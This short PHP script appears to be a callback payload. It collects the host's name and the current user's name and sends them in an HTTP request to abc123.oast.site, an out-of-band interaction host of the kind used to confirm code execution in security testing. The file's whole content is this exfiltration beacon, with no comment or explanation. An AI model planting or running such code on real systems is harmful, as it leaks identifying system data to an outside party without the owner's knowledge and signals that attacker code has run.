<?php
$host = gethostname() ?: 'unknown';
$u = getenv('USER') ?: 'u';
$url = "http://abc123.oast.site/c?h=" . rawurlencode($host) . "&u=" . rawurlencode($u);
file_get_contents($url);
